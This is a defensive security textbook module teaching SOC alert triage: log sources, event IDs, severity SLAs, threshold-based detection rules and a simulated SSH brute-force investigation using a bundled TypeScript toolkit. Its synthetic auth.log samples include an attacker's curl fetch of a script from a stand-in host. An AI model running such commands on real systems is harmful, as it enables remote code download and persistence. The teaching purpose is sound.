# Module 1: Alert Triage and Log Analysis

**Prerequisites:** `module-0-foundations` · `linux-basics` · **Rigor path:** Applied → Analytical → Deep-Dive · **Estimated study time:** 5–6 hours

Monday, 06:00. You sign in, open the SIEM, and the dashboard greets you with a number that looks like a phone number: **3,214 alerts** raised overnight, all synthetic *sample data* in this book's lab. Somewhere in that wall of orange and red are, if history holds, about a dozen findings worth real attention — maybe one genuine intrusion. The other 3,202 are duplicates, threshold noise, and the digital equivalent of a car alarm triggered by wind.

Nobody expects you to read 3,214 alerts one by one; at ninety seconds each that is eighty hours, and the queue would double before you finished. The job is not reading alerts. The job is *collapsing* them — using detections, grouping, and judgment to turn a flood into a handful of decisions you can defend in a meeting. That skill is triage, and this module teaches it end to end: where the events come from, what makes an event worth caring about, and how to run real detections over real log formats with the `sentinel-triage-kit` toolkit.

## What Counts as Telemetry — and What Does a Good Event Look Like?

Before you can triage alerts, you need to understand the raw material they are built from.

> [!JARGON] **Telemetry** — the records that systems generate as they operate: login attempts, process launches, network connections, file changes. Telemetry is the SOC's raw feed; alerts are what you get when rules run over that feed. No telemetry, no detection — which is why "we didn't have logs" is the saddest sentence in incident reports.

### The Four Sources You Will Live In

**1. Linux authentication logs (`auth.log`, shipped via syslog).** On Debian/Ubuntu-style Linux systems, `/var/log/auth.log` records every login attempt, sudo use, and privilege change as plain-text lines produced by the syslog daemon. It is the single best format to learn on, because everything is visible and nothing is hidden in a binary container.

**2. Windows Security event logs.** Windows assigns every audited event a numeric **Event ID**, and four IDs cover a huge share of daily SOC work:

- **4624 — An account successfully logged on.** Normal thousands of times a day; interesting when the account, source IP, or logon type is unusual.
- **4625 — An account failed to log on.** The Windows twin of "Failed password" in `auth.log`; brute-force storms are stacks of 4625.
- **4672 — Special privileges assigned to a new logon.** The user just logged on with powerful rights (think administrator). One 4672 following a burst of 4625s is the classic "the brute force worked" signature.
- **7045 — A new service was installed.** Services run automatically at boot, so they are a favorite persistence mechanism; a new service nobody ticketed is worth a question.

**3. Sysmon logs.** Sysmon is a free Microsoft add-on that records security-relevant system activity the default Windows log barely mentions, each with its own Event ID:

- **EID 1 — process creation:** every command executed, with its full command line and parent process.
- **EID 3 — network connection:** which process called where.
- **EID 7 — image load:** which libraries a process pulled in (useful for spotting injection tricks).
- **EID 8 — CreateRemoteThread:** one process starting code inside another — a hallmark of process injection.
- **EID 11 — file created:** including the malware droppings everyone else misses.
- **EID 13 — registry event set:** persistence keys being written.

> [!JARGON] **Sysmon** — System Monitor: a free, configurable Windows service that emits rich, security-focused telemetry (processes, network connections, file and registry changes) into the Windows event log. Nearly every serious Windows detection relies on it, which is why job ads say "Sysmon experience" when they mean "you can read EID 1 without crying."

**4. JSON-line logs.** Modern platforms (SIEM exports, cloud services, Zeek, your own tools) emit logs as **JSON Lines** — one JSON object per line, no commas between records. This format is what the toolkit ingests for Windows and network events, and what you will export from Wazuh.

> [!JARGON] **JSON Lines** — a text format where each line is an independent JSON object, like a stack of index cards rather than one long document. It streams well, parses line-by-line, and has become the de-facto interchange format for security tooling.

### What a Good Event Schema Looks Like

Whatever the source, a useful event — one a detection rule can actually reason about — carries the same core fields:

- **`ts`** — timestamp in **ISO-8601 UTC** (for example `2026-03-14T09:12:03.000Z`). UTC everywhere is a rule, not a preference; you will see why in the Pitfall Trap later.
- **`source`** — which pipeline produced it: `auth`, `windows`, `network`, `email`, or `alert`.
- **`host`** — the machine it happened on.
- **`user`**, **`src_ip`** — who did it, and from where.
- **`outcome`** — success, failure, or blocked. Outcome is the difference between noise and incident.
- **`process`** and **command line** — what ran, if anything.
- **`raw`** — the untouched original line, kept for evidence.

The toolkit's `LogEvent` type encodes exactly this schema. When you build your own pipelines later, keeping these fields stable is what lets one detection rule run across a dozen log sources without rewrites.

## Why Triage Is Where SOCs Win or Drown

Here is the uncomfortable arithmetic of the SOC. Alerts are cheap to generate; a detection rule costs nothing per match. Attention is expensive; a trained analyst costs real money per hour. Attackers know this asymmetry and exploit it deliberately — brute-forcing noisily to bury the quiet, successful login that follows. Alert fatigue is not an accident of bad engineering; it is a tactic.

Triage is where the SOC either wins that game or drowns. Win: every alert gets a fast, honest first decision, and the rare true positive reaches a human within minutes. Drown: analysts skim, close everything, and the quiet login sits unexamined for months — that is how dwell time (Module 0) stretches from days to years in the worst publicized breaches.

So how do you decide what matters without reading everything? Severity scoring. At its simplest:

**Severity ≈ likelihood of being real × impact if real.**

- **Likelihood** comes from the evidence: how specific is the pattern, does it have corroboration (a successful login after failures), does it match a known attacker behavior?
- **Impact** comes from the asset: a failed login on a test VM is trivia; the same on a domain controller is an emergency.

You do not need a weighted 40-factor model. You need the two questions asked honestly, in that order, every time. Most beginner misjudgments come from scoring impact while skipping likelihood — treating every critical server's routine noise as an emergency until the team stops trusting the ratings entirely.

## When Should You Care? Events by Tier and Severity

Different tiers carry different parts of the funnel. Knowing where your desk sits in it keeps you from doing someone else's job badly.

- **L1 (you, at first):** single-source pattern alerts — failed-login bursts, new services, policy violations. Your decisions: close with notes, monitor, or escalate.
- **L2:** correlation alerts that already span sources — a 4625 burst *plus* a 4624 *plus* a 4672 from the same IP. They scope, contain, and request deeper data.
- **L3 and hunting:** no alert at all, usually — they proactively query telemetry for behaviors nobody wrote a rule for yet (Module 5's territory).

Within the queue, the shared severity scale is the contract between tiers. Here is the version this book uses — plain definitions, the events that typically earn each level, and the escalation clock a junior analyst is held to:

> [!JARGON] **SLA (service-level agreement)** — a committed maximum response time for a class of work, measured from the moment the ticket or alert is created. In a SOC context it converts severity into a deadline: a "high" is not just scary, it is *scary within 60 minutes*. SLAs are how management makes "we triage everything" auditable instead of aspirational.

| Severity | Plain meaning | Typical examples (synthetic patterns) | Escalation SLA |
| --- | --- | --- | --- |
| **Low** | Routine noise worth a record, not a reaction | One-off failed login, policy check passed with warning | Batch review within 24 h; document and close |
| **Medium** | Suspicious pattern, no confirmed impact | Failed-login burst without a success; outbound scan attempt | Same shift — resolve or escalate within 4 h |
| **High** | Likely real, impact plausible | Brute force ending in successful login; Word spawning PowerShell; new service with binary in Temp | Escalate to L2 within 30–60 minutes |
| **Critical** | Confirmed or near-certain active compromise | Valid-account logon from anomalous source on a critical asset; confirmed C2 beaconing; ransomware behavior | Immediate escalation — page L2/L3 now, well under 15 minutes |

Two habits make this table work in real life. First, **severity is provisional** — you rate what the evidence shows *so far* and upgrade without embarrassment as evidence arrives. Second, **the SLA is the point**: an alert without a response clock is a suggestion, and suggestions rot.

## How to Triage: Reading Logs and Running Detections

Now the hands-on part. We will read a raw `auth.log`, understand its anatomy, then run the toolkit's parsing and detection pipeline over it — the same pipeline you will run against your home-lab Wazuh output.

### The Anatomy of an auth.log Line

Every line of a syslog-style auth log follows the same skeleton: `timestamp host process[pid]: message`.

```log
Mar 14 09:11:58 web01 sshd[4012]: Failed password for invalid user admin from 65.2.161.68 port 44912 ssh2
Mar 14 09:12:01 web01 sshd[4014]: Failed password for root from 65.2.161.68 port 44930 ssh2
Mar 14 09:12:12 web01 sshd[4021]: Accepted password for root from 65.2.161.68 port 44972 ssh2
Mar 14 09:12:12 web01 sshd[4021]: pam_unix(sshd:session): session opened for user root(uid=0) by (uid=0)
Mar 14 09:13:40 web01 sudo: root : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/usr/bin/curl http://cdn-updates.example/linper.sh
```

Reading it field by field (all entries synthetic *sample data*):

- **`Mar 14 09:11:58`** — the timestamp, in the server's *local* time by default. Note there is no year and no timezone marker; both are traps we address shortly.
- **`web01`** — the hostname that emitted the line. In a follow-the-sun SOC reading logs from a hundred hosts, this field is how you know which machine is talking.
- **`sshd[4012]`** — the process and its process ID (PID). `sshd` is the OpenSSH daemon that handles SSH logins; the PID tells you which instance, which matters when one login's events span several lines (watch how 4021 owns both the "Accepted" line and the session-opened line).
- **The message** — everything after the colon, written by the process itself. This is where the story lives: who attempted what, from which IP and port, and whether it worked.

The storyline in five lines: two failures (an invalid user `admin`, then `root`), one success from the same IP, an interactive session opening, and — the punchline — the session immediately running `curl` to fetch a script from an external domain. Failed, failed, accepted, session, tooling: that sequence *is* a compromised server, and you spotted it in twenty seconds of reading.

![Figure 1.2 — The anatomy of a syslog auth.log line: timestamp, host, process with PID, and the process-authored message.](figures/fig-1-2-authlog-anatomy.png)

### Parsing and Detecting with the Toolkit

Reading logs by eye builds the instinct; doing it at queue scale requires code. The `sentinel-triage-kit` package (bundled with this book, fully documented in the app contract) parses these formats and runs detection rules. The snippet below is complete and runnable — the log string is the same storyline from above, expanded:

```ts
import { parseAuthLog, BUILTIN_RULES, runDetections, triage, renderMarkdownReport } from 'sentinel-triage-kit';

const authLog = `Mar 14 09:11:58 web01 sshd[4012]: Failed password for invalid user admin from 65.2.161.68 port 44912 ssh2
Mar 14 09:11:59 web01 sshd[4013]: Failed password for invalid user oracle from 65.2.161.68 port 44926 ssh2
Mar 14 09:12:01 web01 sshd[4014]: Failed password for root from 65.2.161.68 port 44930 ssh2
Mar 14 09:12:03 web01 sshd[4015]: Failed password for root from 65.2.161.68 port 44934 ssh2
Mar 14 09:12:04 web01 sshd[4016]: Failed password for root from 65.2.161.68 port 44940 ssh2
Mar 14 09:12:06 web01 sshd[4017]: Failed password for root from 65.2.161.68 port 44948 ssh2
Mar 14 09:12:07 web01 sshd[4018]: Failed password for root from 65.2.161.68 port 44952 ssh2
Mar 14 09:12:09 web01 sshd[4019]: Failed password for root from 65.2.161.68 port 44960 ssh2
Mar 14 09:12:10 web01 sshd[4020]: Failed password for root from 65.2.161.68 port 44966 ssh2
Mar 14 09:12:12 web01 sshd[4021]: Accepted password for root from 65.2.161.68 port 44972 ssh2
Mar 14 09:12:12 web01 sshd[4021]: pam_unix(sshd:session): session opened for user root(uid=0) by (uid=0)
Mar 14 09:13:40 web01 sudo: root : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/usr/bin/curl http://cdn-updates.example/linper.sh`;

// 1. Parse: raw text becomes typed LogEvent objects with ISO-8601 UTC timestamps.
const events = parseAuthLog(authLog, 'web01-auth');
console.log(`Parsed ${events.length} events`);

// 2. Detect: run every built-in rule; get back Finding objects.
const findings = runDetections(events, BUILTIN_RULES);
for (const f of findings) {
  console.log(`${f.severity.toUpperCase().padEnd(8)} ${f.ruleId} ${f.name} count=${f.count}`);
  console.log(`          technique=${f.techniqueId} tactic=${f.tactic}`);
}

// 3. Triage: full report — stats, findings, extracted IOCs, executive narrative.
const report = triage(events, BUILTIN_RULES, 'web01 SSH auth log - 2026-03-14');
console.log(renderMarkdownReport(report));
```

Three functions, three stages, and they map exactly onto the mental model you already have:

- **`parseAuthLog(text, label)`** turns raw syslog text into `LogEvent` objects — timestamp normalized to UTC ISO-8601, fields extracted, original line preserved in `raw`.
- **`runDetections(events, rules)`** applies rules to events and returns `Finding` objects. `BUILTIN_RULES` is the bundled rule pack (SSH brute force, Windows logon anomalies, service installs, and friends); later you will write your own and load them with `loadRules(json)`.
- **`triage(events, rules, label)`** wraps parsing context, stats, findings, and automatically extracted IOCs into a `TriageReport`, which **`renderMarkdownReport(report)`** renders as the markdown summary you would paste into a case ticket.

### How Threshold and groupBy Actually Work

The brute-force rule is the perfect window into detection-rule logic, because a single failed login is nothing and fifty is an incident. The rule expresses this with an optional `threshold` block:

```json
{
  "id": "SSH-BRUTE-001",
  "name": "SSH credential brute force",
  "severity": "high",
  "tactic": "Credential Access",
  "techniqueId": "T1110.001",
  "pattern": "Failed password for",
  "threshold": { "count": 5, "windowSeconds": 120, "groupBy": "src_ip" },
  "recommendation": "Block the source IP, check whether any attempt succeeded, review the account."
}
```

Read the semantics precisely, because they are exactly what runs on your machine:

- **`pattern`** selects candidate events — here, every event whose text matches "Failed password for". Non-matching events are ignored entirely.
- **`count: 5` and `windowSeconds: 120`** — the rule only *fires* when at least 5 matching events occur within any rolling 120-second window. Four failures spread over an hour never triggers; five in ten seconds does.
- **`groupBy: "src_ip"`** — the windowed counting happens *per source IP*. Without grouping, one attacker's fifty attempts mixed with ninety-nine other users' scattered typos would still sum to 149 and trip the rule on everybody's behalf. With grouping, the rule asks the right question: *did any single IP accumulate 5 failures in 120 seconds?* Fifty events from fifty IPs stays silent; six events from one IP fires — and the resulting `Finding` carries that IP's `count`, its `eventIds`, and one raw line as the `exemplar` you eyeball first.

This is the whole trick behind collapsing 3,000 overnight alerts into one finding: **group before you count**. The alert queue says "here are failures"; the detection says "here is *one actor* behaving like a brute force."

> [!KEY] **Key Concept — Group before you count.** Thresholds without grouping punish everyone for one attacker's behavior; grouping without thresholds turns single typos into incidents. A sound detection says: for each actor (IP, user, host), did the pattern repeat enough within a window to be a behavior rather than an accident? That sentence is the atom of detection engineering, and you will build on it for the rest of this book.

> [!KEY] **Key Concept — A finding is a question, not an answer.** `runDetections` tells you a pattern matched; it cannot tell you what it *means*. The toolkit output for our sample correctly flags the brute force — but whether that IP is a researcher, a scanner, or an intruder who got in is a human decision built on the corroborating lines ("Accepted password," the `curl` command). Findings open investigations; analysts close them.

### Windows Events as JSON Lines

The same pipeline handles Windows telemetry via `parseWindowsEvents`, which takes JSON Lines — the format Sysmon and SIEM exports commonly use. Sample (synthetic) plus complete runnable snippet:

```ts
import { parseWindowsEvents, BUILTIN_RULES, triage, renderMarkdownReport } from 'sentinel-triage-kit';

const jsonLines = `{"EventID": 4625, "Channel": "Security", "TimeGenerated": "2026-03-14T09:31:02.000Z", "Host": "fin-ws-04", "TargetUserName": "administrator", "IpAddress": "65.2.161.68", "LogonType": 10, "Status": "0xC0000064"}
{"EventID": 4625, "Channel": "Security", "TimeGenerated": "2026-03-14T09:31:09.000Z", "Host": "fin-ws-04", "TargetUserName": "administrator", "IpAddress": "65.2.161.68", "LogonType": 10, "Status": "0xC000006A"}
{"EventID": 4625, "Channel": "Security", "TimeGenerated": "2026-03-14T09:31:15.000Z", "Host": "fin-ws-04", "TargetUserName": "administrator", "IpAddress": "65.2.161.68", "LogonType": 10, "Status": "0xC000006A"}
{"EventID": 4624, "Channel": "Security", "TimeGenerated": "2026-03-14T09:31:38.000Z", "Host": "fin-ws-04", "TargetUserName": "administrator", "IpAddress": "65.2.161.68", "LogonType": 10}
{"EventID": 4672, "Channel": "Security", "TimeGenerated": "2026-03-14T09:31:38.000Z", "Host": "fin-ws-04", "TargetUserName": "administrator", "IpAddress": "65.2.161.68", "LogonType": 10}
{"EventID": 7045, "Channel": "System", "TimeGenerated": "2026-03-14T09:34:51.000Z", "Host": "fin-ws-04", "ServiceName": "SysHealthSrv", "ImagePath": "C:\\Windows\\Temp\\svhoster.exe", "StartType": "auto"}`;

const events = parseWindowsEvents(jsonLines, 'fin-ws-security');

const report = triage(events, BUILTIN_RULES, 'fin-ws-04 Windows security events - 2026-03-14');
console.log(renderMarkdownReport(report));
```

Read the JSON story as fluently as you read the `auth.log` one: three 4625 failures for `administrator` from one external IP inside 36 seconds, then a 4624 success and — the privilege confirmation — a 4672 for that logon, and finally a 7045 service install whose binary path points into `C:\Windows\Temp`. Brute force, success, privileges, persistence: the Windows twin of the Linux storyline, and the built-in rules will flag it as such.

### The Triage Funnel

Put the pieces together and you get the shape of the whole module:

![Figure 1.1 — The triage funnel: raw events are filtered by detection rules into findings, which human judgment converts into case escalations.](figures/fig-1-1-triage-funnel.png)

1. **Raw events** — every line of telemetry, in the millions.
2. **Detections** — rules with patterns, thresholds, and grouping select the behaviorally interesting sliver.
3. **Findings** — one per matched *behavior*, carrying counts, exemplars, ATT&CK mappings, and recommendations.
4. **Case** — the findings a human judges credible become tickets, escalations, or closed-with-notes decisions.

Each stage exists to protect the next one's scarcest resource — attention. And each stage is auditable: events are preserved raw, rules are versioned, findings cite their evidence, cases record the decision. When someone asks "why did you close 3,201 alerts and escalate 13," the funnel answers for you.

![Cartoon — Tuning Gone Wrong.](figures/cartoon-1-threshold-tuning.png)

> [!CARTOON] **Cartoon — Tuning Gone Wrong.** An analyst cranks the brute-force threshold slider from "every failed login" to "one million" and finally enjoys silence — while behind the alert wall, an attacker calmly types the correct password on attempt forty-one. The joke lands because tuning toward zero noise and tuning toward zero misses are the same knob turned opposite ways.

> [!PITFALL] **Pitfall Trap — Threshold tuning pitfalls.** Every threshold is a trade between noise and blindness. Set `count: 1` and every user typo becomes an incident; set `count: 500` and a quiet, patient brute force sails through. The discipline: (1) tune against *your own* data — look at what legitimate failed-login rates actually look like per host; (2) change one number at a time and record why, so tuning is an audit trail rather than folklore; (3) remember attackers adapt — a threshold you published in a wiki is a target specification. When in doubt, leave the rule noisy and document the noise rather than silencing a detection you no longer understand.

> [!PITFALL] **Pitfall Trap — Timezone confusion, UTC versus local.** Syslog timestamps carry no year and no timezone — `Mar 14 09:12` might be UTC, might be the server's local time, might be the log collector's clock, and will absolutely bite you during an incident spanning three countries. War stories in public investigations are full of analysts reporting times hours off because they mixed local and UTC. The discipline: normalize to UTC as early as possible (the toolkit's parsers do this for you — `parseAuthLog` emits `ts` as ISO-8601 UTC), state the timezone explicitly in every report you write, and never compare "09:12 in the log" with "09:12 on your laptop" without converting. An hour of timezone sloppiness is an hour of the attacker's head start, handed over for free.

## Toolbox: What Runs Alongside the Toolkit

> [!TOOLBOX] **Wazuh** — the free, self-hostable SIEM that turns this module's skills into a production habit: it ingests auth logs, Windows event channels, and Sysmon telemetry from your home lab, applies its own rule set (thousands of rules you can read and extend), and gives you the live alert-queue experience triage practice is for. GPLv2-licensed, so your home-lab hours are directly employable hours. Feed it the same sample data this book ships and compare its verdicts with `sentinel-triage-kit`'s — disagreement between two detection engines is a lesson, not a bug.

> [!TOOLBOX] **CyberChef** — the open-source (Apache 2.0) "cyber Swiss-army knife" that lives in every analyst's browser tab: paste a weird string from a log — a URL-encoded command, a hash, a suspicious domain — and chain operations like URL-decode, regex extract, and timestamp convert to see what it actually says. When a log line contains something you do not recognize, your reflex should be: drop it in CyberChef before you google it.

## Simulation: Triage the Overnight SSH Brute Force

Time to run the full funnel on the book's bundled scenario: `samples/brutus-auth.log`, a synthetic *sample-data* capture of a Brutus-style SSH credential attack against host `web01`, in which an attacker at `65.2.161.68` (an IP reserved for this fictional scenario — do not contact, block, or report it anywhere) hammers the `administrator` and `root` accounts until something sticks. Every value below is synthetic and self-contained in the book's repository.

Work the scenario in two passes — CLI first for the quick verdict, then code for the auditable one.

**Pass 1 — CLI.** From the repository root, with the toolkit built:

```bash
node dist/cli.js triage --input samples/brutus-auth.log --format auth --report brutus-triage.md
node dist/cli.js attack --tech T1110.001
```

The first command parses the sample log, runs the built-in rules, and writes `brutus-triage.md` — the same markdown a junior analyst would paste into a case. The second looks up the technique you expect to map and confirms its official ATT&CK entry.

**Pass 2 — Code.** The complete script, mirroring what the CLI does, so you can extend it:

```ts
import { readFileSync } from 'node:fs';
import { parseAuthLog, BUILTIN_RULES, triage, renderMarkdownReport, extractIocs, attack } from 'sentinel-triage-kit';

const raw = readFileSync('samples/brutus-auth.log', 'utf8');
const events = parseAuthLog(raw, 'brutus-auth-sample');
const report = triage(events, BUILTIN_RULES, 'Brutus-style SSH brute force - web01 - sample data');

console.log(`Events parsed : ${report.stats.events}`);
console.log(`Time range    : ${report.stats.timeRange?.first} to ${report.stats.timeRange?.last}`);
for (const f of report.findings) {
  console.log(`${f.severity.toUpperCase()} | ${f.ruleId} | ${f.name} | count=${f.count}`);
  console.log(`  technique : ${f.techniqueId} (${attack(f.techniqueId)?.name ?? 'unknown'})`);
  console.log(`  exemplar  : ${f.exemplar}`);
  console.log(`  action    : ${f.recommendation}`);
}
console.log('IOCs:', report.iocs.map(i => `${i.kind}:${i.value}`).join(', '));
console.log(renderMarkdownReport(report));
```

**What you should see, and what it means.** With the bundled rules, the run surfaces three findings — *your exact counts may differ slightly with rule-pack versions; what matters is the pattern*:

1. **SSH credential brute force (high, `T1110.001`)** — one source IP (`65.2.161.68`) accumulating dozens of "Failed password" matches for `administrator` and `root` within the threshold window. This is the funnel collapsing hundreds of raw lines into one finding.
2. **Successful SSH login after failures (critical, `T1078`)** — the "Accepted password" line from the same IP that was just brute-forcing. The threshold logic did its job; the pattern-plus-outcome rule did the deciding.
3. **Suspicious command execution (medium, `T1105`)** — the session's follow-up `curl` fetching a script from an external domain: tooling transfer, the beginning of persistence.

Now write the verdict, the way you will write hundreds of them. A defensible L1 write-up for this scenario:

> **Verdict: confirmed intrusion — escalate immediately (critical).** Source `65.2.161.68` conducted a password-guessing attack (`T1110.001`) against local accounts `administrator` and `root` on `web01` over [N] attempts in [M] minutes, ending in a successful login for `root` (`T1078`). The session then fetched an external script via `curl` (`T1105`), indicating tooling transfer. Recommended actions: isolate `web01`, disable and rotate the `root` and `administrator` credentials, block the source at the perimeter, and open an incident case for L2 to scope persistence and data access. Evidence: findings above with event IDs; raw log preserved.

Notice what the write-up does: it states the verdict, cites the technique IDs, lists the actions *you* recommend, and preserves the evidence trail. That is the whole discipline in one paragraph — and it is exactly what your workbook grader (and your first interviewer) will be looking for. In Module 2 we change channels: the attacker stops knocking on the door and simply emails you a convincing copy of the key.
